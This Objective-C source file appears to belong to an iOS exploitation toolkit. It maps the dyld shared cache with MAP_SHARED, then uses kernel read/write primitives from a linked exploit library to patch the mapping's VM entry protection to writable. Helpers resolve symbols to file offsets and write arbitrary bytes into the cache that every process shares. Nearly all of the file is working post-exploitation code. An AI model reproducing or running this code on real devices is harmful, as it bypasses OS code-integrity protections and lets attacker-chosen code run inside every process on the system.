#import "dsc_kwrite.h"
#import <Foundation/Foundation.h>
#import <sys/mman.h>
#import <dlfcn.h>
#import <mach-o/dyld.h>

#define DSC_PATH "/System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64e"

extern const void *_dyld_get_shared_cache_range(size_t *length);

int dsc_kwrite_init(dsc_kwrite_ctx_t *ctx) {
    if (!ctx) return -1;
    memset(ctx, 0, sizeof(*ctx));

    // get runtime shared cache info
    size_t cache_len = 0;
    const void *cache_base = _dyld_get_shared_cache_range(&cache_len);
    if (!cache_base || !cache_len) {
        NSLog(@"[dsc_kwrite] _dyld_get_shared_cache_range failed");
        return -1;
    }
    ctx->cache_base = (uint64_t)(uintptr_t)cache_base;
    ctx->cache_size = cache_len;
    NSLog(@"[dsc_kwrite] shared cache: base=0x%llx size=0x%zx",
          (unsigned long long)ctx->cache_base, ctx->cache_size);

    // open the cache file
    ctx->fd = open(DSC_PATH, O_RDONLY);
    if (ctx->fd < 0) {
        NSLog(@"[dsc_kwrite] open(%s) failed: %s", DSC_PATH, strerror(errno));
        return -1;
    }

    off_t file_size = lseek(ctx->fd, 0, SEEK_END);
    if (file_size <= 0) {
        NSLog(@"[dsc_kwrite] lseek failed");
        close(ctx->fd);
        ctx->fd = -1;
        return -1;
    }

    // mmap MAP_SHARED — this is the critical part
    // MAP_SHARED means we map the same UBC pages that back the cache for all processes
    ctx->mapped = mmap((void *)0x200000000ULL, file_size,
                       PROT_READ, MAP_SHARED, ctx->fd, 0);
    if (ctx->mapped == MAP_FAILED) {
        NSLog(@"[dsc_kwrite] mmap(MAP_SHARED) failed: %s", strerror(errno));
        close(ctx->fd);
        ctx->fd = -1;
        return -1;
    }
    ctx->mapped_size = (size_t)file_size;
    NSLog(@"[dsc_kwrite] mmap'd at %p (size 0x%zx)", ctx->mapped, ctx->mapped_size);

    ctx->ready = true;
    return 0;
}

int dsc_kwrite_make_writable(dsc_kwrite_ctx_t *ctx) {
    if (!ctx || !ctx->ready) return -1;

    // this requires kernel R/W from the exploit
    // calls: gettask() → findvmmap() → findvmmapentry() → patchentryprot()
    //
    // the actual kwrite sequence (from lara-f2 vfs.m):
    //   uint64_t task = gettask();
    //   uint64_t vm_map = findvmmap(task);
    //   uint64_t entry = findvmmapentry(vm_map, (uint64_t)ctx->mapped);
    //   patchentryprot(entry, PROT_READ | PROT_WRITE, PROT_READ | PROT_WRITE);
    //
    // when linked against lara's exploit libs, replace this stub:

#if HAVE_KERNEL_RW
    uint64_t task = gettask();
    if (!task) { NSLog(@"[dsc_kwrite] gettask failed"); return -1; }

    uint64_t vm_map = findvmmap(task);
    if (!vm_map) { NSLog(@"[dsc_kwrite] findvmmap failed"); return -1; }

    uint64_t entry = findvmmapentry(vm_map, (uint64_t)ctx->mapped);
    if (!entry) { NSLog(@"[dsc_kwrite] findvmmapentry failed"); return -1; }

    patchentryprot(entry, PROT_READ | PROT_WRITE, PROT_READ | PROT_WRITE);
    NSLog(@"[dsc_kwrite] mmap region now writable via patchentryprot");
    return 0;
#else
    NSLog(@"[dsc_kwrite] make_writable: stub — needs kernel R/W (link against lara exploit libs)");
    return -1;
#endif
}

int dsc_kwrite_patch(dsc_kwrite_ctx_t *ctx, uint64_t file_offset, const void *data, size_t len) {
    if (!ctx || !ctx->ready || !data || !len) return -1;

    if (file_offset + len > ctx->mapped_size) {
        NSLog(@"[dsc_kwrite] patch out of bounds: offset=0x%llx len=0x%zx size=0x%zx",
              (unsigned long long)file_offset, len, ctx->mapped_size);
        return -1;
    }

    memcpy((uint8_t *)ctx->mapped + file_offset, data, len);
    NSLog(@"[dsc_kwrite] patched %zu bytes at offset 0x%llx", len, (unsigned long long)file_offset);
    return 0;
}

int dsc_kwrite_read(dsc_kwrite_ctx_t *ctx, uint64_t file_offset, void *out, size_t len) {
    if (!ctx || !ctx->ready || !out || !len) return -1;

    if (file_offset + len > ctx->mapped_size) return -1;
    memcpy(out, (uint8_t *)ctx->mapped + file_offset, len);
    return 0;
}

void dsc_kwrite_destroy(dsc_kwrite_ctx_t *ctx) {
    if (!ctx) return;
    if (ctx->mapped && ctx->mapped != MAP_FAILED) {
        munmap(ctx->mapped, ctx->mapped_size);
    }
    if (ctx->fd >= 0) close(ctx->fd);
    memset(ctx, 0, sizeof(*ctx));
}

int dsc_resolve_symbol(dsc_kwrite_ctx_t *ctx, const char *framework_path,
                       const char *symbol_name, dsc_symbol_t *out) {
    if (!ctx || !ctx->ready || !framework_path || !symbol_name || !out) return -1;
    memset(out, 0, sizeof(*out));

    // try dlsym for simple cases — gives us the runtime address
    // then we compute file_offset = (runtime_addr - cache_base)
    // this works because the shared cache is mapped contiguously
    void *handle = dlopen(framework_path, RTLD_NOLOAD);
    if (!handle) {
        // try without the full path for framework bundles
        NSString *name = [[NSString stringWithUTF8String:framework_path] lastPathComponent];
        handle = dlopen([name UTF8String], RTLD_NOLOAD);
    }

    if (handle) {
        // strip leading underscore for dlsym
        const char *clean_name = symbol_name;
        if (clean_name[0] == '_') clean_name++;

        void *sym = dlsym(handle, clean_name);
        if (sym) {
            uint64_t addr = (uint64_t)(uintptr_t)sym;
            if (addr >= ctx->cache_base && addr < ctx->cache_base + ctx->cache_size) {
                out->vmaddr = addr;
                out->file_offset = addr - ctx->cache_base;
                out->name = strdup(symbol_name);
                NSLog(@"[dsc_kwrite] resolved %s via dlsym: vmaddr=0x%llx fileoff=0x%llx",
                      symbol_name, (unsigned long long)addr,
                      (unsigned long long)out->file_offset);
                return 0;
            }
        }
    }

    // fallback: use choma for ObjC method names, class refs, etc.
    // this requires the choma library to be linked
#if HAVE_CHOMA
    DyldSharedCache *dsc = dsc_init_from_path(DSC_PATH);
    if (!dsc) return -1;

    DyldSharedCacheImage *image = NULL;
    MachO *macho = dsc_lookup_macho_by_path(dsc, framework_path, &image);
    if (!macho || !image) { dsc_free(dsc); return -1; }

    __block int found = -1;
    dsc_image_enumerate_symbols(dsc, image, ^(const char *name, uint8_t type,
                                              uint64_t vmaddr, bool *stop) {
        if (strcmp(name, symbol_name) == 0) {
            out->vmaddr = vmaddr;
            out->type = type;
            out->name = strdup(name);

            DyldSharedCacheFile *file = NULL;
            out->file_offset = dsc_vmaddr_to_fileoff(dsc, vmaddr, &file);
            found = 0;
            *stop = true;
        }
    });

    dsc_free(dsc);
    return found;
#else
    NSLog(@"[dsc_kwrite] resolve_symbol: dlsym failed and choma not linked");
    return -1;
#endif
}

// --- test runner ---

void dsc_run_tests(const dsc_test_t *tests, int count) {
    int passed = 0, failed = 0;
    for (int i = 0; i < count; i++) {
        NSLog(@"[test] running: %s", tests[i].name);
        bool ok = tests[i].fn();
        if (ok) {
            NSLog(@"[test] PASS: %s", tests[i].name);
            passed++;
        } else {
            NSLog(@"[test] FAIL: %s", tests[i].name);
            failed++;
        }
    }
    NSLog(@"[test] results: %d passed, %d failed, %d total", passed, failed, passed + failed);
}
